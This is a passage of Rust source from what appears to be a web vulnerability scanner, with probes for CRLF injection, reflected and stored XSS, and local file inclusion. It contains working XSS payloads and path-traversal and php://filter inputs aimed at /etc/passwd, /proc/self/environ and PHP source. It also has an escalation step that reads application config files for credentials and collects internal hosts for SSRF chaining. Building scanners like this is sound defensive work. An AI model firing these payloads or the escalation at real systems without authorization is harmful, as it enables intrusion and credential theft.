                .map(|v| v == marker)
                .unwrap_or(false)
        };
        let r1 = send_site(client, site, &pl).await;
        if hit(&r1) {
            let r2 = send_site(client, site, &pl).await;
            if hit(&r2) {
                return Some(finding(
                    "crlf",
                    "CRLF / HTTP response header injection",
                    "high",
                    site,
                    format!(
                        "A CR/LF sequence injected into the {} was copied into the response headers (our injected `X-Cfx-Inj` header appeared), so an attacker can inject arbitrary response headers - session fixation via `Set-Cookie`, cache poisoning, or response splitting.",
                        site.where_label()
                    ),
                ));
            }
        }
    }
    None
}

/// Source-list tokens that permit nothing on their own.
///
/// `'unsafe-eval'` allows `eval()` but names no place a script may come from,
/// so a list holding only these admits no script at all. Same for
/// `'unsafe-hashes'` with no hash beside it, and `'strict-dynamic'`, which
/// relaxes host matching for scripts already trusted rather than trusting any.
const CSP_INERT: [&str; 6] = [
    "'unsafe-eval'",
    "'unsafe-hashes'",
    "'strict-dynamic'",
    "'report-sample'",
    "'wasm-unsafe-eval'",
    "'none'",
];

/// True when the response's CSP permits no script to run at all, so a reflected
/// payload cannot execute by any route.
///
/// Deliberately narrow, and the wider rule was tried and rejected with data.
/// "CSP has no 'unsafe-inline', therefore an injected event handler cannot
/// run" is true of the handler and false of the endpoint. Measured against
/// xssmaze on 2026-10-02 it would have suppressed six exploitable endpoints to
/// silence four controls, because blocking inline does not block exploitation:
///
///   csp-bypass-level2   'nonce-abc123' is fixed, so an injected script can carry it
///   nonce-level1        the nonce is per-request, but the reflection lands INSIDE
///                       the nonce'd script, so breaking the JS string runs under it
///   cspbypass-level6    script-src * blocks inline and allows any external script
///   modern-bypass-12    the value lands in a quoted <script src>, so it picks the URL
///
/// The discriminator is where the reflection lands relative to script the page
/// already trusts, and this oracle does not measure that: it proves a tag
/// reflected raw, not the context it reflected into. So the only safe test left
/// is whether anything can run at all, which catches csp-bypass-level3
/// (`script-src 'unsafe-eval'`, no source of any kind) and nothing exploitable.
///
/// Report-only headers are ignored, because they do not enforce. Several
/// enforcing headers all apply, so any one of them admitting nothing is enough.
fn csp_admits_no_script(r: &Resp) -> bool {
    for (name, value) in &r.headers {
        if name != "content-security-policy" {
            continue;
        }
        for policy in value.split(',') {
            // Highest-ranking directive present wins: script-src-elem over
            // script-src over default-src.
            let mut best = (0u8, Vec::<String>::new());
            for directive in policy.split(';') {
                let mut it = directive.split_whitespace();
                let Some(key) = it.next() else { continue };
                let rank = match key.to_ascii_lowercase().as_str() {
                    "script-src-elem" => 3,
                    "script-src" => 2,
                    "default-src" => 1,
                    _ => continue,
                };
                if rank > best.0 {
                    best = (rank, it.map(|t| t.to_ascii_lowercase()).collect());
                }
            }
            if best.0 == 0 {
                continue; // nothing here governs script
            }
            // Every enforcing policy has to allow a script for it to run, so one
            // that allows none settles it. Returning false on the first
            // permissive policy instead was wrong and a test caught it: two
            // headers, the second dead, and script cannot run.
            if best.1.iter().all(|t| CSP_INERT.contains(&t.as_str())) {
                return true;
            }
        }
    }
    false
}

/// Whether attacker-controlled bytes in this response can execute in a browser.
///
/// Reflected markup only matters if something runs it. xssmaze makes the point
/// with four endpoints that reflect a payload raw and are still not
/// vulnerable, because the response is served as `application/json` or
/// `text/plain`: its own note says reporting XSS there is a false positive.
/// Measured on 2026-10-02 those four were four of our nine false positives
/// against its 27 precision controls.
///
/// The first version of this asked whether the response is parsed as a
/// document, and that was the wrong question. It cost four true positives,
/// all JSONP served as `application/javascript`: nothing parses those as a
/// document, and they execute anyway in any page that includes the URL with a
/// script tag, which is exactly what xssmaze's notes on callback-level1 and
/// json-xss-level1 describe. Script types belong on this list.
///
/// A missing or unparseable Content-Type counts as executable. That is the
/// conservative direction: a browser with nothing to go on may sniff, and a
/// missed finding is worse here than a reported one.
fn executes_in_browser(r: &Resp) -> bool {
    let Some(ct) = r.header("content-type") else {
        return true;
    };
    let ct = ct
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    if ct.is_empty() {
        return true;
    }
    // Two ways to execute. Parsed as a document: HTML, XHTML, SVG and XML all
    // carry script. Loaded as a script: a JSONP response is included with a
    // script tag and runs, whatever its bytes look like as markup. JSON, plain
    // text and everything else do neither.
    matches!(
        ct.as_str(),
        "text/html"
            | "application/xhtml+xml"
            | "image/svg+xml"
            | "application/xml"
            | "text/xml"
            | "application/javascript"
            | "text/javascript"
            | "application/x-javascript"
            | "application/ecmascript"
            | "text/ecmascript"
    )
}

/// Where a reflected value landed, as far as an HTML parser is concerned.
///
/// This is the discriminator the XSS oracle was missing, and the reason a
/// bare-attribute payload was ruled out rather than written. A string like
/// `onmouseover=alert(1)` reflects verbatim out of any app that encodes `<`
/// and `>`, so matching it alone reports every echoed value in an error page.
/// Asking *where* it landed separates the two: measured against xssmaze, 72
/// endpoints reflect it outside any start tag and are not findings, and 33
/// reflect it into a tag's attribute area and are.
#[derive(Debug, PartialEq, Eq)]
enum Spot {
    /// Not inside an element start tag. Text, a comment, an attribute of a tag
    /// that has already closed: nothing an injected attribute can reach.
    Elsewhere,
    /// Inside a start tag with no quote open, so an injected `onX=` is a new
    /// attribute on that element.
    Unquoted,
    /// Inside an attribute value opened by this quote. An injected `onX=` is
    /// more text in the value and does nothing; closing the quote first is
    /// what makes it a handler, and a target that encodes the quote has
    /// nothing to exploit.
    Quoted(char),
}

fn attr_spot(body: &str, idx: usize) -> Spot {
    if idx > body.len() || !body.is_char_boundary(idx) {
        return Spot::Elsewhere;
    }
    let head = &body[..idx];
    let Some(lt) = head.rfind('<') else {
        return Spot::Elsewhere;
    };
    // A `>` after the last `<` means that tag already closed.
    if head.rfind('>').is_some_and(|gt| gt > lt) {
        return Spot::Elsewhere;
    }
    // `<` has to open an element, so `<!--`, `</` and a stray `<` in text are
    // all Elsewhere. An element name starts with an ASCII letter.
    if !body[lt..]
        .chars()
        .nth(1)
        .is_some_and(|c| c.is_ascii_alphabetic())
    {
        return Spot::Elsewhere;
    }
    // Track which quote is open, so an inner quote inside a double-quoted
    // handler is not mistaken for the attribute's own: in
    // `<div onclick="handle('VALUE` the attribute quote is the double, and
    // injecting a single one closes the JS string without leaving the value.
    let mut open: Option<char> = None;
    for c in body[lt..idx].chars() {
        match open {
            None if c == '"' || c == '\'' => open = Some(c),
            Some(q) if c == q => open = None,
            _ => {}
        }
    }
    match open {
        Some(q) => Spot::Quoted(q),
        None => Spot::Unquoted,
    }
}

/// Would a payload reflected into this response actually run in a browser?
///
/// Two conditions, and both have cost a false positive in the past. The response has to
/// be something a browser parses as a document or loads as a script, which is
/// `executes_in_browser`. And its own Content-Security-Policy has to admit a script
/// source at all, which is `csp_admits_no_script` inverted.
///
/// Extracted because it was written out in five places in three different arrangements,
/// including two spelled `!(a && !b)`, which clippy flagged and was right to: a negated
/// conjunction with an inner negation is a sentence nobody reads correctly twice. Naming
/// it also means the next oracle that needs the question asks it the same way.
fn runs_in_browser(r: &Resp) -> bool {
    executes_in_browser(r) && !csp_admits_no_script(r)
}

/// `needle` in `hay`, ignoring case, without lowercasing a whole response body
/// unless it has to. The exact check is the common path and allocates nothing;
/// the fallback only runs where a target transformed what it echoed.
fn contains_ci(hay: &str, needle: &str) -> bool {
    hay.contains(needle)
        || hay
            .to_ascii_lowercase()
            .contains(&needle.to_ascii_lowercase())
}

/// The same page, asked for with nothing injected into it.
///
/// Query and fragment stripped, because the whole point is a request that
/// carries no payload: if the detector comes back from this, it came out of
/// storage rather than out of the request.
fn read_back_url(url: &str) -> String {
    let cut = url.find(['?', '#']).unwrap_or(url.len());
    url[..cut].to_string()
}

/// Did the target hand the payload back to us to re-send?
///
/// This is the line between stored XSS and self-XSS, and the read-back cannot
/// see it on its own. The probe client keeps cookies, so an application that
/// round-trips a value through `Set-Cookie` gets its own payload sent back on
/// the next request and reflects it, and a read-back that carried no payload
/// in its URL has carried one in its headers. Nothing is stored on the server
/// and nobody but the tester is affected: an attacker cannot set a victim's
/// cookie by asking for a page.
///
/// xssmaze's realworld_input-level6 is the case, and its own note says so:
/// "the lang parameter reflects on the same request and is also stored in a
/// cookie that reflects on later requests". It was being reported as stored,
/// which is a more severe class than the truth and the kind of thing a
/// customer would rightly bounce.
///
/// The marker rather than the whole detector, because the cookie carries the
/// value whether or not the tag survived the round trip intact.
fn sets_cookie_with(r: &Resp, needle: &str) -> bool {
    r.headers
        .iter()
        .any(|(k, v)| k == "set-cookie" && contains_ci(v, needle))
}

/// Is a read-back worth a request on this site?
///
/// A form body is the obvious place a payload gets stored, and it was the
/// only place this asked. That was an assumption about applications rather
/// than about the protocol: OWASP VulnerableApp's PersistentXSSInHTMLTag
/// levels store the value of a `comment` *query* parameter and serve the
/// accumulated store to everyone, which is stored XSS delivered by a GET.
///
/// Header and path sites are left out. Neither is a place an application
/// collects content from a user, so the read-back would be a request spent on
/// every endpoint in a pass to cover a shape nothing has.
fn stores_from_here(site: &Site) -> bool {
    matches!(site.loc, Loc::BodyForm | Loc::BodyJson | Loc::Query)
}

/// Did the payload survive into a request that did not carry it?
///
/// Two bare GETs, both of which have to show the detector. One would be
/// enough to prove it came back; two also prove it stayed, which is the
/// difference between a stored payload and a server that echoed the last
/// thing it saw to whoever asked next.
async fn persisted(client: &Client, read_url: &str, detector: &str, marker: &str) -> bool {
    for _ in 0..2 {
        let Some(r) = probe::send(client, "GET", read_url, None).await else {
            return false;
        };
        // A read-back that is handed the value again is reading our own state
        // back, whichever request set it.
        if sets_cookie_with(&r, marker) {
            return false;
        }
        if !runs_in_browser(&r) || !contains_ci(&r.body, detector) {
            return false;
        }
    }
    true
}

/// Reflected XSS where the filter runs before the app's own decoding.
///
/// An app that checks for `<` and then URL-decodes the value has checked the
/// wrong string. Sending the payload one encoding layer up steps over the
/// check: `%253C` passes a `<` test and arrives at the sink as `%3C`, which
/// the app decodes to `<`. Same for a parameter the app base64-decodes, where
/// a raw payload never reaches the sink at all and the app answers a fixed
/// error.
///
/// Nothing about the oracle changes. Only the wire encoding of the payload
/// moves; the detector is still the whole tag back raw in the response, so a
/// target that encodes `<` on the way out cannot produce it.
///
/// Two payloads and three layers, and it runs only where the marker reflected
/// and every payload came back filtered, which is the one place the requests
/// are worth spending. Measured against xssmaze: 3 endpoints want base64, 3
/// want a second URL layer and 1 wants a third.
async fn probe_xss_encoded(
    client: &Client,
    site: &Site,
    cases: &[(&str, String, String)],
) -> Option<Value> {
    use base64::Engine as _;
    for (ctx, payload, detector) in cases.iter().take(2) {
        let once = probe::pct_encode(payload);
        let layers = [
            ("a second URL-encoding layer", once.clone()),
            ("a third URL-encoding layer", probe::pct_encode(&once)),
            (
                "base64",
                base64::engine::general_purpose::STANDARD.encode(payload),
            ),
        ];
        for (how, wire) in layers {
            let Some(r) = send_site(client, site, &wire).await else {
                continue;
            };
            if !runs_in_browser(&r) || !contains_ci(&r.body, detector) {
                continue;
            }
            let again = send_site(client, site, &wire).await;
            if !again
                .map(|x| contains_ci(&x.body, detector))
                .unwrap_or(false)
            {
                continue;
            }
            return Some(finding(
                "xss",
                "Reflected cross-site scripting (XSS)",
                "high",
                site,
                format!(
                    "A payload injected into the {} was rejected as sent and accepted through {}: `{}` appears raw and unescaped in the {} response. The filter runs before the application's own decoding, so it inspects a string the sink never sees.",
                    site.where_label(),
                    how,
                    detector,
                    ctx
                ),
            ));
        }
    }
    None
}

/// Reflected XSS where `<` is unavailable but the value lands inside a tag.
///
/// Tried only after every tag payload has failed, so it costs one request on
/// the endpoints that need it and none anywhere else. This is the whole
/// inattr, charlimit, encodingedge and sanitizer-edge shape: angle brackets
/// stripped or encoded, quotes left alone, the value sitting in
/// `<input value="HERE">`. No tag can be opened and the endpoint is still
/// exploitable, which is why 33 of them read as detection failures.
///
/// Sound for the same reason the tag payloads are. There, the app's encoding
/// of `<` and `>` is the discriminator. Here it is the app's encoding of the
/// attribute's own quote, plus the position: the detector has to come back
/// inside a start tag with no quote still open, which is the definition of a
/// new attribute on that element. An app that encodes `"` cannot produce it,
/// and 3 of xssmaze's endpoints do exactly that and are correctly silent.
async fn probe_xss_attribute(
    client: &Client,
    site: &Site,
    marker: &str,
    plain: &Resp,
) -> Option<Value> {
    if !runs_in_browser(plain) {
        return None;
    }
    // Where the plain marker landed, which is where a payload will land. Free:
    // this is the baseline response the caller already has.
    let idx = plain.body.find(marker)?;
    // `onmouseover` needs a mouse, and that is a property of this payload
    // rather than of the bug. A handler attribute on an attacker-controlled
    // element is the finding; which event fires it is the report's problem.
    let (payload, detector, ctx) = match attr_spot(&plain.body, idx) {
        Spot::Elsewhere => return None,
        Spot::Unquoted => (
            format!("{marker} onmouseover=alert({marker}) x"),
            format!(" onmouseover=alert({marker})"),
            "an unquoted attribute slot",
        ),
        Spot::Quoted(q) => (
            format!("{marker}{q} onmouseover=alert({marker}) x"),
            format!("{q} onmouseover=alert({marker})"),
            "a quoted attribute value",
        ),
    };

    let landed = |body: &str| -> bool {
        body.find(detector.as_str())
            // One past the detector's first character, which for the quoted
            // case is the quote that closes the value. Outside it, the slot is
            // the tag's attribute area or this is not a handler.
            .is_some_and(|j| attr_spot(body, j + 1) == Spot::Unquoted)
    };

    let r = send_site(client, site, &payload).await?;
    if !runs_in_browser(&r) || !landed(&r.body) {
        return None;
    }
    let again = send_site(client, site, &payload).await?;
    if !landed(&again.body) {
        return None;
    }
    Some(finding(
        "xss",
        "Reflected cross-site scripting (XSS)",
        "high",
        site,
        format!(
            "A payload injected into the {} was reflected into {} with the quoting intact (`{}` appears raw), so it closes out of the value and becomes an event-handler attribute on that element. No `<` is needed: the tag is already there and the injected value adds an attribute to it.",
            site.where_label(),
            ctx,
            detector.trim()
        ),
    ))
}

async fn probe_xss(client: &Client, site: &Site) -> Option<Value> {
    let marker = format!("cfx{}z{}", site.url.len(), site.param.len());
    let plain = send_site(client, site, &marker).await?;
    // Case-insensitively, because a target that upper-cases, title-cases or
    // swaps the case of what it echoes is still echoing it. This check is the
    // gate on sending any payload at all, so an exact match here abandoned the
    // whole probe before it started: xssmaze's casemanip family and
    // encodingedge-level4 reflect every payload raw and were never sent one.
    // The marker is lowercase with digits, so lowercasing the body is enough.
    if !contains_ci(&plain.body, &marker) {
        return None; // not reflected at all
    }
    // SOUND oracle: every payload injects a full HTML TAG carrying an event handler, and the detector
    // is that ENTIRE tag. It fires ONLY when the tag reflects with `<`, the tag name, and `>` all raw
    // (a genuine markup breakout). We deliberately do NOT use payloads that need no structural char - a
    // bare `onfocus=`/`onmouseover=` "unquoted-attribute" string, or a `';alert()//` JS-string break -
    // because those match ANY raw reflection, including a value echoed as plain text inside an error
    // page. On an app that HTML-encodes `<`/`>`/`"` (e.g. ASP.NET default), those strings still reflect
    // verbatim and produced a FALSE POSITIVE; requiring the intact `<tag ...>` makes the app's encoding
    // of `<`/`>` the discriminator, which is exactly what determines exploitability.
    let m = &marker;
    // Five payloads, all of which require the WHOLE tag back intact, which is
    // what keeps the oracle sound. The fourth is the same breakout in mixed
    // case, because a filter that pattern-matches `<img`, `<svg` or `<script`
    // in lowercase is common and cheap to write, and nothing in the first three
    // gets past it. VulnerableApp's XSSWithHtmlTagInjection level 2 is exactly
    // that: `<svg onload=...>` and `<script>` come back empty, and
    // `<ImG SrC=x OnErRoR=...>` comes back raw inside the div.
    //
    // Seven in total, and the last three were each chosen by measuring the
    // marginal gain of a candidate rather than by picking well-known payloads.
    // Sixteen candidates were tried against the endpoints the first four
    // missed, including the usual marquee, autofocus, audio, nested-tag and
    // context-break shapes; fourteen of them recovered nothing the other two
    // did not already cover. Adding all sixteen would have been sixteen extra
    // requests per site for the benefit of two payloads.
    //
    // The fifth is a plain `<script>`, and it is last because it only costs a
    // request where all four others already failed. Every one of the first four
    // carries an event handler on a non-script tag, so a filter that strips
    // handler attributes by name, or denies `img` and `svg` by tag name, takes
    // all four and leaves `<script>` untouched. Measured on xssmaze: 23
    // endpoints reflect `<script>alert(...)</script>` raw while none of the
    // first four come back intact, including the whole attrname, mutfilter,
    // obfuscation, payloadfilt and whitespace families. The detector is the
    // same shape as the others, the opening tag and the closing tag back raw,
    // so it holds the oracle's line: a target that encodes `<` or `>` cannot
    // produce it.
    let cases: [(&str, String, String); 7] = [
        (
            "HTML",
            format!("{m}\"'><img src=x onerror=alert({m})>"),
            format!("<img src=x onerror=alert({m})>"),
        ),
        (
            "HTML",
            format!("{m}\"'><svg onload=alert({m})>"),
            format!("<svg onload=alert({m})>"),
        ),
        (
            "<script>",
            format!("{m}</script><svg onload=alert({m})>"),
            format!("</script><svg onload=alert({m})>"),
        ),
        (
            "HTML",
            format!("{m}\"'><ImG SrC=x OnErRoR=alert({m})>"),
            format!("<ImG SrC=x OnErRoR=alert({m})>"),
        ),
        (
            "HTML",
            format!("{m}\"'><script>alert({m})</script>"),
            format!("<script>alert({m})</script>"),
        ),
        // Entity-encoded parentheses, for a filter that strips `(` and `)` and
        // leaves everything else. A browser decodes entities in an attribute
        // value before the handler is compiled, so this runs exactly as the
        // literal form would, and the detector still needs the whole tag back.
        (
            "HTML",
            format!("{m}\"'><img src=x onerror=alert&lpar;{m}&rpar;>"),
            format!("<img src=x onerror=alert&lpar;{m}&rpar;>"),
        ),
        // An unlisted handler on a tag that fires it without the user doing
        // anything. `open` makes `ontoggle` run on parse, which matters: a
        // payload needing a click is a weaker finding, and that is why this is
        // `details` rather than any of the dozen other spare handlers.
        (
            "HTML",
            format!("{m}\"'><details open ontoggle=alert({m})>"),
            format!("<details open ontoggle=alert({m})>"),
        ),
    ];
    // Set by any payload whose value the application handed back in a cookie.
    // Once that has happened the read-back is carrying the payload itself and
    // cannot say anything about the server's own state.
    let mut cookie_echo = false;
    for (ctx, payload, detector) in &cases {
        let r = send_site(client, site, payload).await;
        if r.as_ref().is_some_and(|x| sets_cookie_with(x, m)) {
            cookie_echo = true;
        }
        // Case-insensitive on purpose, and it does not weaken the oracle. What
        // makes the detector sound is that `<`, `>`, the tag name and the
        // handler all come back raw, and HTML tag and attribute names are
        // case-insensitive, so `<IMG SRC=X ONERROR=...>` is parsed as a tag
        // exactly as the lowercase form is. A target that encodes `<` or `>`
        // still cannot produce either.
        //
        // What the case does change is whether this particular payload's
        // JavaScript would run, since `ALERT` is not `alert`. The finding is
        // that markup injection is possible, which is true and is what the
        // report says; xssmaze's own answer for casemanip-level3 is to send
        // the payload upper-cased so the target's swap produces lowercase.
        let reflected = r
            .as_ref()
            .map(|x| contains_ci(&x.body, detector.as_str()))
            .unwrap_or(false);
        // A tag that reflects raw into a response nothing parses as a document
        // is not an XSS. Checked here rather than before the payloads, because
        // the content type of the reflecting response is the one that matters
        // and an endpoint can answer differently under injection.
        let runnable = r.as_ref().is_some_and(runs_in_browser);
        if reflected && runnable {
            // The same observation is two different findings. A detector in
            // the response to the request that carried it is reflected XSS;
            // the same detector coming back from a request that carried
            // nothing is stored, which is worse and is what the report should
            // say. So ask about persistence before settling for reflected.
            //
            // Nothing extra is written to get this. Every payload has already
            // gone to the body site by the time this runs, so whatever a POST
            // stores is stored either way: the only thing that was missing is
            // reading it back. xssmaze's stored-level1 is exactly the case
            // that hid behind this, because its POST response re-renders the
            // whole list and the reflection is visible without a follow-up
            // GET, so the reflected branch answered first every time.
            if stores_from_here(site) && !cookie_echo {
                let read = read_back_url(&site.url);
                if persisted(client, &read, detector, m).await {
                    return Some(finding(
                        "xss_stored",
                        "Stored cross-site scripting (XSS)",
                        "critical",
                        site,
                        format!(
                            "A payload injected into the {} was stored and served back on a plain GET of {} that carried no payload at all, with `{}` raw and unescaped. Two separate requests returned it, so it is persisted rather than echoed, and it reaches every visitor to that page rather than only someone following a crafted link.",
                            site.where_label(),
                            read,
                            detector
                        ),
                    ));
                }
            }
            let again = send_site(client, site, payload).await;
            if again
                .map(|x| contains_ci(&x.body, detector.as_str()))
                .unwrap_or(false)
            {
                return Some(finding(
                    "xss",
                    "Reflected cross-site scripting (XSS)",
                    "high",
                    site,
                    format!(
                        "A payload injected into the {} was reflected into the {} response with `<`, `>` and the tag intact (`{}` appears raw and unescaped), so the injected markup executes in the victim's browser.",
                        site.where_label(),
                        ctx,
                        detector
                    ),
                ));
            }
        }
    }
    // Every tag payload failed, so either the app encodes `<` or it filters
    // tag names. If the value sits inside a tag, it can still carry a handler.
    if let Some(f) = probe_xss_attribute(client, site, m, &plain).await {
        return Some(f);
    }
    // Or the filter saw a string the sink never sees.
    if let Some(f) = probe_xss_encoded(client, site, &cases).await {
        return Some(f);
    }
    // Or nothing came back in the write response and the payload is sitting on
    // the page anyway. An application that answers a POST with a redirect or a
    // bare 201 shows nothing at the point of injection, which is the common
    // shape for a real form and the one a reflected-only oracle cannot see.
    if stores_from_here(site) && !cookie_echo {
        let read = read_back_url(&site.url);
        for (_ctx, _payload, detector) in &cases {
            if persisted(client, &read, detector, m).await {
                return Some(finding(
                    "xss_stored",
                    "Stored cross-site scripting (XSS)",
                    "critical",
                    site,
                    format!(
                        "A payload injected into the {} produced nothing in the response to that request, and came back on a plain GET of {} carrying no payload, with `{}` raw and unescaped. Two separate requests returned it, so it is persisted and reaches every visitor to that page.",
                        site.where_label(),
                        read,
                        detector
                    ),
                ));
            }
        }
    }
    None
}

// ---------------------------------------------------------------- LFI / traversal
/// What a response leaked for a given LFI payload, or None. Handles Unix/Windows file reads,
/// `/proc/self/environ` disclosure, and PHP source via the `php://filter` wrapper (raw `<?php` or its
/// base64 signature `PD9waHA`).
/// What a response leaked, given what the endpoint says WITHOUT a payload.
///
/// Every branch requires the marker to be absent from the baseline, because a
/// page that already contains it proves nothing. That is not hypothetical: the
/// php:// branch reported seven file-read findings against a static
/// `mutillidae-test-scripts.txt`, a documentation file full of `<?php`
/// examples, which contains the marker no matter what we send.
fn lfi_leak(payload: &str, body: &str, baseline: &str) -> Option<&'static str> {
    let win = |b: &str| {
        b.contains("[extensions]") || b.contains("[fonts]") || b.contains("for 16-bit app support")
    };
    let environ = |b: &str| {
        b.contains("HTTP_HOST=")
            || b.contains("HTTP_USER_AGENT=")
            || (b.contains("PATH=") && b.contains("PWD="))
    };
    let php = |b: &str| b.contains("<?php") || b.contains("<?=") || b.contains("PD9waHA");

    if is_passwd(body) && !is_passwd(baseline) {
        return Some("/etc/passwd");
    }
    if win(body) && !win(baseline) {
        return Some("windows/win.ini");
    }
    if payload.contains("self/environ") && environ(body) && !environ(baseline) {
        return Some("/proc/self/environ");
    }
    if payload.starts_with("php://") && php(body) && !php(baseline) {
        return Some("PHP source via php:// wrapper");
    }
    None
}

async fn probe_lfi(
    client: &Client,
    site: &Site,
    baseline: &Resp,
    learned: &std::sync::Mutex<Vec<crate::chain::InternalTarget>>,
) -> Option<Value> {
    if is_passwd(&baseline.body) {
        return None;
    }
    let payloads = [
        "../../../../../../../../etc/passwd",
        "....//....//....//....//....//etc/passwd",
        "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
        "/etc/passwd",
        // process environment (often readable when /etc/passwd is not, and leaks secrets/session)
        "../../../../../../../../proc/self/environ",
        // Windows: relative traversal + absolute paths
        "..\\..\\..\\..\\..\\..\\windows\\win.ini",
        "C:\\windows\\win.ini",
        "C:/windows/win.ini",
        // PHP wrapper source disclosure (raw + base64)
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/resource=index.php",
    ];
    // Four spellings first, the rest only if one of them moved the page.
    //
    // This oracle is the most expensive in the engine: measured over eight
    // sites it was 59 of about 129 engine-seconds, because it is the longest
    // payload list and every one of them is a round trip against a target that
    // takes a quarter of a second to answer under a pass.
    //
    // The four cover the distinct techniques - unix relative, unix absolute, a
    // PHP wrapper, Windows absolute - and the rule for spending the other six is
    // that SOMETHING has to have happened. A parameter that is used to build a
    // path cannot be handed `../../etc/passwd` and answer exactly as it did for
    // its own value: it either includes something, or fails to, and either way
    // the page changes. A parameter that answers identically is not a file path,
    // and the encoding variants of a technique that produced no reaction at all
    // are not going to produce one.
    //
    // The bypass variants stay reachable where they matter. An application that
    // strips `../` still answers differently to `etc/passwd` than to its own
    // value, so the door opens and `....//` gets its turn.
    let first: &[&str] = &[
        "../../../../../../../../etc/passwd",
        "/etc/passwd",
        "php://filter/convert.base64-encode/resource=index.php",
        "C:\\windows\\win.ini",
    ];
    let mut moved = false;
    let mut order: Vec<&str> = first.to_vec();
    order.extend(payloads.iter().filter(|p| !first.contains(p)));
    let cheap = first.len();

    // Sending the list concurrently was tried and reverted: over the same five
    // endpoints it took the pass from 123s to 215s, tripled the pacer's
    // back-off and pushed SQL injection from 64 engine-seconds to 337 as
    // everything queued behind the burst. The per-host ceiling was not idle.
    //
    // A failed request still costs that payload and not the rest, which is what
    // hid Mutillidae's `?page=` file read when the probe aborted on a timeout.
    for (i, p) in order.iter().enumerate() {
        if i == cheap && !moved {
            // Nothing reacted to any technique. The remaining payloads are
            // spellings of techniques that just produced no reaction.
            break;
        }
        let Some(r) = send_site(client, site, p).await else {
            continue;
        };
        if !moved && page_reacted(&r, baseline) {
            moved = true;
        }
        if let Some(what) = lfi_leak(p, &r.body, &baseline.body) {
            let Some(again) = send_site(client, site, p).await else {
                continue;
            };
            if lfi_leak(p, &again.body, &baseline.body).is_some() {
                // `/etc/passwd` proves the bug and is worth nothing to an
                // attacker. What it is worth is the file next to it, so look -
                // briefly, and only now. See `secrets`.
                let reached = lfi_reach_secrets(client, site, p, baseline, learned).await;
                let severity = if reached.is_empty() {
                    "high"
                } else {
                    "critical"
                };
                let mut f = Finding::new(
                    "plessor-inject",
                    "lfi",
                    "Local file inclusion / path traversal",
                    severity,
                    &site.url,
                )
                .method(&site.method)
                .param(&site.param)
                .location(site.where_token())
                .describe(format!(
                    "A traversal/wrapper payload in the {} returned `{what}` -- the parameter \
                     is used to build a file path without containment.{}",
                    site.where_label(),
                    secrets_sentence(&reached)
                ));
                if !reached.is_empty() {
                    f = f
                        .with("secrets_reachable", json!(reached))
                        .with("chained", json!(true));
                }
                return Some(f.build());
            }
        }
    }
    None
}

/// Did the endpoint answer this payload differently from its own value?
///
/// Deliberately coarse: a different status, or a body whose size moved past the
/// noise a dynamic page makes on its own. It is not evidence of a leak - that is
/// `lfi_leak`'s job - only evidence that the parameter reaches something that
/// cares what it says.
fn page_reacted(r: &Resp, baseline: &Resp) -> bool {
    if r.status != baseline.status {
        return true;
    }
    let a = baseline.body.len() as i64;
    let b = r.body.len() as i64;
    // Tokens and timestamps wobble a page by a few bytes; 2% or 64 bytes,
    // whichever is larger, is past that on any real page.
    (a - b).abs() > (a / 50).max(64)
}

/// Follow a confirmed file read to the application's own configuration.
///
/// Bounded: the files in `secrets::SECRET_FILES` at up to `secrets::DEPTHS`
/// levels up, and it stops at the first depth that answers for a given file. On
/// an endpoint with no traversal this costs nothing, because it is only reached
/// after a leak has been confirmed twice.
async fn lfi_reach_secrets(
    client: &Client,
    site: &Site,
    worked: &str,
    baseline: &Resp,
    learned: &std::sync::Mutex<Vec<crate::chain::InternalTarget>>,
) -> Vec<Value> {
    let Some(style) = crate::secrets::traversal_style(worked) else {
        // An absolute path proved the read without proving a traversal
        // spelling, so there is nothing to reuse and nothing to guess.
        return Vec::new();
    };
    // Once per (host, parameter). A routing parameter gives the same sink a
    // dozen URLs, and this escalation costs eighteen requests each time.
    let key = format!("{}|{}", host_of(&site.url), site.param);
    if let Some(cached) = crate::secrets::cached_reach(&key) {
        // The cache is process-wide, so a second scan in the same daemon hits
        // it. Re-learn the addresses from what it holds: the escalation pass
        // reads that list, and a cache that skips the SIDE EFFECT quietly turns
        // the chain off for every run after the first. It did exactly that.
        learn_from(&cached, learned);
        return cached;
    }
    let mut out = Vec::new();
    for f in crate::secrets::SECRET_FILES {
        for depth in 0..crate::secrets::DEPTHS {
            let payload = format!("{}{}", style.repeat(depth), f.path);
            let Some(r) = send_site(client, site, &payload).await else {
                continue;
            };
            if let Some(keys) = crate::secrets::is_the_file(f, &r.body, &baseline.body) {
                // The file is a map as well as a disclosure: it names the
                // database, the cache and the internal services by address.
                // Those addresses go into the pass's learned list, where a
                // confirmed SSRF can be pointed at them afterwards. Hosts only;
                // the values beside them are passwords and never leave here.
                let hosts = crate::secrets::internal_hosts(&r.body);
                out.push(json!({
                    "file": f.label,
                    "path": payload,
                    // Names only. The values arrived; they are not written down.
                    "keys": keys,
                    "names_internal": hosts
                        .iter()
                        .map(|(h, p)| format!("{h}:{p}"))
                        .collect::<Vec<_>>(),
                }));
                break;
            }
        }
    }
    crate::secrets::remember_reach(&key, &out);
    learn_from(&out, learned);
    out
}

/// Pull the addresses a config-file escalation recorded into the pass's learned
/// list.
///
/// Reads them back out of the finding rather than off a second variable, so the
/// cached path and the fresh path cannot disagree about what was learned.
fn learn_from(reached: &[Value], learned: &std::sync::Mutex<Vec<crate::chain::InternalTarget>>) {
    let Ok(mut l) = learned.lock() else { return };
    for entry in reached {
        let Some(names) = entry.get("names_internal").and_then(|v| v.as_array()) else {
            continue;
        };
        for n in names.iter().filter_map(|v| v.as_str()) {
            let Some((host, port)) = n.rsplit_once(':') else {
                continue;
            };
            let Ok(port) = port.parse::<u16>() else {
                continue;
            };
            if !l.iter().any(|t| t.host == host && t.port == port) {
                l.push(crate::chain::InternalTarget {
                    host: host.to_string(),
                    port,
                    service: String::new(),
                    banner: String::new(),
                });
            }
        }
    }
}

/// The sentence a reachable config file adds to an LFI finding.
fn secrets_sentence(reached: &[Value]) -> String {
    if reached.is_empty() {
        return " No application configuration file was reachable from this parameter at the \
                depths tried, so the read is confined to what the traversal already showed."
            .to_string();
    }
    let names: Vec<&str> = reached
        .iter()
        .filter_map(|v| v.get("file").and_then(|s| s.as_str()))
        .collect();
    format!(
        " It also reads the application's own configuration ({}), which is the escalation: the \
         credentials in those files are the database, the session signing key and whatever cloud \
         account the deployment runs as, and none of them are rotated by fixing this parameter. \
         Treat every secret in them as disclosed and rotate first. Only the key NAMES are recorded \
